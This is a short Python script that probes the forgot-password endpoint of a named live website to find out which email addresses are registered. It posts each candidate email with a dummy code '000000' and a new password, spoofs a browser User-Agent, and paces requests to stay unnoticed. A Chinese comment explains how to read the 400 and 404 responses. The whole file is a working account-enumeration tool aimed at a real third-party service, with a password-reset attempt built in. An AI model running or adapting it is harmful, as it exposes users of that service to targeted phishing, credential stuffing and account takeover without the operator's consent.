import json,time,urllib.request,ssl
ctx=ssl.create_default_context()
def check(host,email):
    body=json.dumps({"email":email,"code":"000000","new_password":"Aa123456!01ot"}).encode()
    req=urllib.request.Request(f"https://{host}/api/v1/auth/forgot-password",data=body,
        headers={"Content-Type":"application/json","User-Agent":"Mozilla/5.0"})
    d=json.loads(urllib.request.urlopen(req,timeout=20,context=ctx).read().decode())
    return d.get("status_code"), d.get("msg")
for e in ["candidate1@x.com","candidate2@x.com"]:
    print(e, check("cn.smone.me", e)); time.sleep(3)
# 400/验证码错误 = 已注册；404/用户不存在 = 未注册